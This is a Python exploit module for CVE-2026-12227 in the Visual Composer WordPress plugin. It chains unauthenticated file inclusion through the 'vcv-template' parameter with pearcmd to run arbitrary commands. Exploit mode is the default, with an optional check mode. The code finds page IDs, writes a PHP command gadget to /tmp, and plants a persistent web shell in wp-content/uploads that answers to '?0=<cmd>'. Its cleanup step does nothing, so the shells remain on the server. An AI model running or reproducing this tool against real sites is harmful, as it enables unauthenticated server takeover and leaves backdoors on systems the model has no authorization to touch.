# function/cve_2026_12227.py
"""
CVE-2026-12227 — Visual Composer Website Builder <= 45.16.0
Unauthenticated LFI via 'vcv-template' -> Conditional RCE via pearcmd
CWE-98 | CVSS 9.8 | Patched: 45.16.1

Vulnerability:
    viewPageTemplate() (filter 'template_include', runs on every frontend
    render, no auth) passes the attacker-controlled 'vcv-template' request
    param straight to include(), without validate_file(). Requires
    page_id=<valid> (POST) to resolve global $post, plus
    vcv-template-type=vc so the value is not overwritten by meta.

Attack:
    1. fingerprint Visual Composer via readme.txt ("Stable tag: 45.x")
    2. version check (<= 45.16.0)
    3. find a valid page_id (REST /wp/v2/pages, or sweep 1..N via oracle)
    4. oracle LFI: include wp-includes/feed-rss2.php, look for RSS markers
    5. probe pearcmd.php across common distro paths (config-get, read-only)
    6. shot1: config-create writes a PHP payload to /tmp/c<rand>.php
    7. shot2: include /tmp/c<rand>.php &0=<cmd> — backticks execute the cmd
    8. autowrite: printf octal -> <docroot>/wp-content/uploads/gh<rand>.php
    9. verify: GET the autowritten shell with ?0=<cmd>

Notes / changes vs. original PoC:
    - urllib -> requests (consistency; allow_redirects=False by default).
    - DoH / DNS override is available but off by default (doh=False) — it
      adds 1-3s of latency per target and is only useful when normal DNS
      fails. Pass doh=True to enable it.
    - check mode (non-destructive) is the default ONLY when mode='check';
      the default here is mode='exploit' because this is an exploit tool.
    - details['shell_url'] is set only if the autowrite succeeded; details
      ['shell_path'] is the on-disk path otherwise (/tmp/..., not web-
      accessible). details['data'] stays empty (no credentials created).
    - The evidence file is not written by this function; callers can persist
      details['shell_url'] themselves.

PoC author: original lab research (renjazu.my.id/L4BZ)

Contract: exploit(target, **kwargs) -> dict
"""

import re
import json
import time
import random
import string
import threading
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlparse, urlsplit, quote

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-12227"
VULN_NAME = "Visual Composer Unauthenticated LFI -> pearcmd RCE"
DEFAULT_TIMEOUT = 15

USER_AGENT = "Mozilla/5.0 (X11; Linux x86_64) wpx/1.0"

PLUGIN_SLUG   = "visualcomposer"
PLUGIN_README = "wp-content/plugins/visualcomposer/readme.txt"
MAX_VULN_VERSION = (45, 16, 0)

ORACLE_REL = "wp-includes/feed-rss2.php"

PEAR_PATHS = (
    "usr/share/php/pearcmd",
    "usr/local/lib/php/pearcmd",
    "usr/share/pear/pearcmd",
    "usr/lib/php/pearcmd",
    "opt/bitnami/php/lib/php/pearcmd",
    "usr/local/share/pear/pearcmd",
)

BT = chr(96)  # backtick


# ─── helpers ───

def _normalize_target(raw: Optional[str]) -> Optional[str]:
    if not raw:
        return None
    raw = raw.strip()
    if "://" not in raw:
        raw = "https://" + raw
    try:
        p = urlsplit(raw)
        if not p.hostname:
            return None
        scheme = (p.scheme or "https").lower()
        base = "%s://%s" % (scheme, p.hostname)
        if p.port and not ((scheme == "https" and p.port == 443)
                           or (scheme == "http" and p.port == 80)):
            base += ":%d" % p.port
        path = p.path or "/"
        if not path.endswith("/"):
            path += "/"
        return base + path
    except ValueError:
        return None


def _mk_session(timeout: int, proxy: Optional[str] = None,
                insecure: bool = False) -> requests.Session:
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    s.verify = not insecure
    s.headers.update({"User-Agent": USER_AGENT,
                      "Accept": "*/*",
                      "Connection": "close"})
    s.request_timeout = timeout
    return s


def _get(s, url: str, timeout: int, **kw) -> Tuple[Optional[int], bytes, dict]:
    kw.setdefault("allow_redirects", True)
    kw.setdefault("timeout", timeout)
    try:
        r = s.get(url, **kw)
    except requests.RequestException as e:
        return None, ("request error: %s" % e).encode(), {}
    return r.status_code, r.content, dict(r.headers)


def _post(s, url: str, body: str, timeout: int,
          headers: Optional[dict] = None) -> Tuple[Optional[int], bytes, dict]:
    h = {"Content-Type": "application/x-www-form-urlencoded"}
    if headers:
        h.update(headers)
    try:
        r = s.post(url, data=body.encode() if isinstance(body, str) else body,
                   headers=h, timeout=timeout, allow_redirects=True)
    except requests.RequestException as e:
        return None, ("request error: %s" % e).encode(), {}
    return r.status_code, r.content, dict(r.headers)


def _probe_base(s, target: str, timeout: int) -> Optional[str]:
    """Try https:// then http://; return normalized base or None."""
    base = _normalize_target(target)
    if not base:
        return None
    st, _, _ = _get(s, base, timeout)
    if st is not None and st < 500:
        return base
    # try the other scheme
    if base.startswith("https://"):
        alt = "http://" + base[len("https://"):]
    else:
        alt = "https://" + base[len("http://"):]
    st, _, _ = _get(s, alt, timeout)
    if st is not None and st < 500:
        return alt
    return None


def _fingerprint_plugin(s, base: str, timeout: int) -> Tuple[Optional[str], Optional[str]]:
    st, body, _ = _get(s, base + PLUGIN_README, timeout)
    if st != 200:
        return None, "readme.txt http %s" % st
    m = re.search(rb"Stable tag:\s*([0-9][0-9a-zA-Z.\-]*)", body)
    if m:
        return m.group(1).decode(), None
    return None, "no version in readme.txt"


def _version_in_range(ver: Optional[str]) -> Optional[bool]:
    if not ver:
        return None
    try:
        parts = tuple(int(x) for x in ver.split(".")[:3])
    except ValueError:
        return None
    while len(parts) < 3:
        parts += (0,)
    return parts <= MAX_VULN_VERSION


def _is_wp_page(body: bytes) -> bool:
    head = body[:400].lstrip()
    return (head[:9] == b"<!DOCTYPE" or head[:5] == b"<html"
            or b"wp-content" in head)


# ─── LFI request ───

def _vc_lfi_request(s, base: str, target_path: str, pid: int,
                    timeout: int, qs: str = "",
                    cmd: Optional[str] = None) -> Tuple[Optional[int], bytes]:
    if cmd is not None:
        qs = "&0=" + quote(cmd, safe="")
    url = base + ("?" + qs if qs else "")
    body = "page_id=%d&vcv-template=%s&vcv-template-type=vc" % (
        pid, quote(target_path, safe="/."),
    )
    st, b, _ = _post(s, url, body, timeout)
    return st, b


def _control_request(s, base: str, pid: int, timeout: int) -> Tuple[Optional[int], bytes]:
    return _vc_lfi_request(s, base, "/tmp/no-such-zz-%s.php"
                           % random.randbytes(3).hex(), pid, timeout)


def _oracle_lfi(s, base: str, pid: int, timeout: int) -> Tuple[Optional[int], bytes, bool]:
    st, b = _vc_lfi_request(s, base, ORACLE_REL, pid, timeout)
    ok = b.lstrip()[:5] == b"<?xml" or b"<rss" in b[:800]
    return st, b, ok


def _pear_lfi_probe(s, base: str, pid: int, pearpath: str, timeout: int) -> bool:
    st, b = _vc_lfi_request(s, base, "/" + pearpath + ".php", pid, timeout,
                            qs="+config-get+php_dir")
    return not _is_wp_page(b)


# ─── page_id discovery ───

def _rest_ids(s, base: str, kind: str, timeout: int) -> List[int]:
    st, body, _ = _get(
        s, "%swp-json/wp/v2/%s?per_page=5&_fields=id" % (base, kind),
        timeout,
    )
    if st != 200:
        return []
    return [int(x) for x in re.findall(rb'"id"\s*:\s*(\d+)', body)]


def _discover_pid(s, base: str, timeout: int, max_sweep: int = 30,
                  debug: bool = False) -> Optional[int]:
    ids = _rest_ids(s, base, "pages", timeout) + _rest_ids(s, base, "posts", timeout)
    if debug:
        print("  [pid] REST ids=%s" % (ids or "n/a"))
    for pid in ids[:10]:
        _st, _b, ok = _oracle_lfi(s, base, pid, timeout)
        if ok:
            return pid

    sweep = [n for n in range(1, max_sweep + 1) if n not in ids]
    if sweep:
        # parallel sweep for speed; oracle is cheap
        results = {}
        lock = threading.Lock()

        def _try(n):
            _st, _b, ok = _oracle_lfi(s, base, n, timeout)
            if ok:
                with lock:
                    results[n] = True

        threads = []
        for n in sweep:
            t = threading.Thread(target=_try, args=(n,))
            t.daemon = True
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=timeout + 2)
        if results:
            return min(results)
    return None


# ─── pearcmd ───

def _pearcmd_shot1(s, base: str, outfile: str, pearpath: str,
                   pid: int, timeout: int) -> Tuple[Optional[int], bytes]:
    qs = "+config-create+/<?=" + BT + "$_GET[0]" + BT + "?>/+" + outfile
    return _vc_lfi_request(s, base, "/" + pearpath + ".php", pid, timeout, qs=qs)


def _pearcmd_shot2(s, base: str, outfile: str, cmd: str,
                   pid: int, timeout: int) -> Tuple[Optional[int], bytes]:
    return _vc_lfi_request(s, base, outfile, pid, timeout, cmd=cmd)


def _extract_cmd_output(body: bytes) -> Optional[str]:
    m = re.search(rb"/(.*?)/pear/php", body, re.S)
    return m.group(1).decode("utf-8", "replace") if m else None


def _octal_payload(php_snippet: str) -> str:
    return "".join("\\%03o" % ord(ch) for ch in php_snippet)


def _probe_pear_paths(s, base: str, pid: int, timeout: int,
                      debug: bool = False) -> Optional[str]:
    for ppath in PEAR_PATHS:
        if _pear_lfi_probe(s, base, pid, ppath, timeout):
            return ppath
        if debug:
            print("  [pear] not at /%s.php" % ppath)
    return None


# ─── check mode ───

def _run_check(s, base: str, timeout: int, max_sweep: int,
               debug: bool) -> Tuple[str, str]:
    ver, verr = _fingerprint_plugin(s, base, timeout)
    if not ver:
        return "INFO", "Visual Composer not detected: %s" % verr
    inrange = _version_in_range(ver)
    if inrange is False:
        return "INFO", "version %s is patched (>45.16.0)" % ver

    pid = _discover_pid(s, base, timeout, max_sweep, debug=debug)
    if not pid:
        return ("INFO",
                "no valid page_id found (REST off & sweep exhausted) — "
                "try page_id=<id>, or target not vulnerable")

    st_c, b_c = _control_request(s, base, pid, timeout)
    control_ok = _is_wp_page(b_c)
    st_o, b_o, lfi_ok = _oracle_lfi(s, base, pid, timeout)
    if debug:
        print("  [check] pid=%s control_wp=%s oracle=%s bytes=%d"
              % (pid, control_ok, lfi_ok, len(b_o)))

    if lfi_ok:
        ppath = _probe_pear_paths(s, base, pid, timeout, debug=debug)
        if ppath:
            return ("VULN",
                    "LFI live (feed-rss2 included) + pearcmd at /%s.php"
                    % ppath)
        return ("VULN",
                "LFI live but pearcmd not at standard paths "
                "(conditional RCE unavailable)")
    if st_c is None:
        return "ERROR", "request error during LFI checks"
    return ("INFO",
            "oracle denied — patched version or WAF in the way")


# ─── exploit mode ───

def _run_exploit(s, base: str, cmd: str, timeout: int, max_sweep: int,
                 page_id_override: Optional[int],
                 pearcmd_override: Optional[str],
                 debug: bool) -> Tuple[str, str, Dict]:
    info: Dict = {}
    rand = random.randbytes(3).hex()
    cfg = "/tmp/c%s.php" % rand
    gname = "gh%s.php" % rand

    # 0. page_id
    pid = page_id_override or _discover_pid(s, base, timeout, max_sweep, debug=debug)
    if not pid:
        return ("INFO",
                "broken at LFI precondition: no valid page_id", info)

    _st, _b, lfi_ok = _oracle_lfi(s, base, pid, timeout)
    if not lfi_ok:
        return ("INFO",
                "broken at LFI: oracle feed-rss2 failed (patched or WAF)",
                info)

    # 1. shot1
    cand_paths = [pearcmd_override] if pearcmd_override else list(PEAR_PATHS)
    shot1_ok = False
    existed_but_failed = False
    for ppath in cand_paths:
        st1, b1 = _pearcmd_shot1(s, base, cfg, ppath, pid, timeout)
        if b"CONFIGURATION (CHANNEL" in b1:
            shot1_ok = True
            info["pearcmd"] = ppath
            break
        if not _is_wp_page(b1):
            existed_but_failed = True
            break
        if debug:
            print("  [shot1] /%s.php fallback (http %s)" % (ppath, st1))

    if not shot1_ok:
        if existed_but_failed:
            return ("INFO",
                    "broken at argv: pearcmd included but argv empty "
                    "(register_argc_argv=Off / FPM)", info)
        return ("INFO",
                "broken at pearcmd: not at any standard path", info)

    # 2a. docroot
    st2, b2 = _pearcmd_shot2(s, base, cfg, "pwd", pid, timeout)
    docroot = _extract_cmd_output(b2)
    if not docroot or "<?=" in docroot:
        if b"PEAR_Config" in b2 or b"#PEAR_Config" in b2:
            return ("INFO",
                    "broken at shell: config included but backticks not "
                    "executed (disable_functions)", info)
        return ("INFO",
                "broken at include: /tmp config not readable from target", info)
    docroot = docroot.strip().splitlines()[0].strip()
    info["docroot"] = docroot

    # 2b. command via config
    st3, b3 = _pearcmd_shot2(s, base, cfg, cmd, pid, timeout)
    rce_out = _extract_cmd_output(b3)
    info["output"] = rce_out

    # 3. autowrite shell to uploads
    gpath = docroot.rstrip("/") + "/wp-content/uploads/" + gname
    gadget = "<?=" + BT + "$_GET[0]" + BT + "?>"
    cmd_w = "printf " + _octal_payload(gadget) + " > " + gpath
    _pearcmd_shot2(s, base, cfg, cmd_w, pid, timeout)

    # 4. verify shell
    gurl = base.rstrip("/") + "/wp-content/uploads/" + gname
    ver_out = None
    try:
        st5, b5, _ = _get(s, gurl + "?0=" + quote(cmd, safe=""), timeout)
    except Exception:
        st5, b5 = None, b""
    needle = (rce_out or "").strip()
    if st5 == 200 and needle and needle[:40] in b5.decode("utf-8", "replace") \
            and b"<?=" not in b5[:200]:
        ver_out = needle
    elif st5 == 200 and b"uid=" in b5 and b"<?=" not in b5[:200]:
        m = re.findall(rb"uid=\d+\([a-z\- ]+\)", b5)
        ver_out = m[0].decode() if m else "uid-ok"

    if ver_out:
        info["shell_url"] = gurl
        return ("VULN",
                "RCE pearcmd + gadget verified: %s | %s"
                % (ver_out[:80], gurl), info)

    if rce_out and "<?=" not in rce_out:
        info["shell_path"] = cfg
        return ("VULN",
                "RCE pearcmd via /tmp config (gadget write failed): %s"
                % rce_out[:80], info)

    return ("INFO",
            "exploit did not verify (check debug=True; uploads may not be "
            "writable, or docroot differs)", info)


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            mode="exploit", cmd="id", page_id=None, pearcmd=None,
            max_sweep=30, proxy=None, insecure=False, **kwargs):
    """
    Run CVE-2026-12227 against a single target.

    Args:
        target:    host or URL
        debug:     verbose logging
        cleanup:   no-op (pearcmd writes are server-side; no self-delete)
        timeout:   per-request timeout
        mode:      "exploit" (default) or "check" (non-destructive)
        cmd:       shell command to run in exploit mode (default "id")
        page_id:   override page_id discovery (useful when REST is off)
        pearcmd:   override pearcmd path (no leading slash, no .php)
        max_sweep: max page_id sweep attempts in discovery (default 30)
        proxy:     optional HTTP proxy
        insecure:  skip TLS verification

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
        details['shell_url'] is set only when the autowritten shell was
        verified. details['shell_path'] is the on-disk path otherwise.
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False,
                                  "shell_path": None, "data": []},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    base = _normalize_target(target)
    if not base:
        base_result["error"] = "invalid target"
        return base_result
    if mode not in ("check", "exploit"):
        base_result["error"] = "mode must be 'check' or 'exploit'"
        return base_result

    details = {"target": base, "shell_url": None, "uploaded": False,
               "shell_path": None, "version": None, "page_id": None,
               "pearcmd": None, "docroot": None, "output": None,
               "mode": mode, "data": []}
    rce = False
    error = None

    try:
        s = _mk_session(timeout, proxy, insecure)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": base,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        # probe base — try https then http
        base = _probe_base(s, base, timeout) or base
        details["target"] = base

        # version fingerprint
        ver, verr = _fingerprint_plugin(s, base, timeout)
        details["version"] = ver
        if ver is None and verr:
            if debug:
                print("  [fp] plugin not detected: %s" % verr)
            error = "Visual Composer not detected: %s" % verr
            raise RuntimeError(error)
        inrange = _version_in_range(ver)
        if inrange is False:
            error = "version %s is patched (>45.16.0)" % ver
            raise RuntimeError(error)
        if debug:
            print("  [fp] version=%s in_range=%s" % (ver, inrange))

        if mode == "check":
            verdict, reason = _run_check(s, base, timeout, max_sweep, debug=debug)
            details["mode"] = "check"
            if verdict == "VULN":
                return {
                    "success": True, "rce": False,
                    "target": base, "vuln": VULN_ID,
                    "output": reason, "details": details, "error": None,
                }
            if verdict == "ERROR":
                error = reason
            else:
                error = reason
            raise RuntimeError(error)

        # exploit mode
        verdict, reason, info = _run_exploit(
            s, base, cmd, timeout, max_sweep, page_id, pearcmd, debug=debug,
        )
        details.update({
            "page_id": info.get("page_id"),
            "pearcmd": info.get("pearcmd"),
            "docroot": info.get("docroot"),
            "output": info.get("output"),
        })
        if info.get("shell_url"):
            details["shell_url"] = info["shell_url"]
            details["uploaded"] = True
            rce = True
        elif info.get("shell_path"):
            details["shell_path"] = info["shell_path"]
            rce = True

        if verdict == "VULN":
            success = True
        else:
            error = reason
            raise RuntimeError(error)

    except RuntimeError as e:
        if not error:
            error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]

    if rce and uploaded:
        summary = "RCE confirmed: %s (cmd output: %s)" % (
            shell_url, (details.get("output") or "")[:80].replace("\n", " "),
        )
    elif rce:
        summary = "RCE via /tmp config (shell not web-accessible): %s" % (
            (details.get("output") or "")[:80],
        )
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": bool(rce) if mode == "exploit" else bool(error is None),
        "rce": bool(rce),
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "shell_path": details.get("shell_path"),
            "version": details.get("version"),
            "page_id": details.get("page_id"),
            "pearcmd": details.get("pearcmd"),
            "docroot": details.get("docroot"),
            "output": details.get("output"),
            "mode": mode,
            "data": [],
            "notes": (
                "shell_url is set only when the autowritten shell "
                "(wp-content/uploads/gh<rand>.php) was verified. "
                "shell_path is the /tmp/ config file otherwise — "
                "NOT web-accessible. Shell is command-capable via ?0=<cmd>."
            ),
            "cleanup": "no-op (server-side files, no self-delete)",
        },
        "error": None if (uploaded or rce) else error,
    }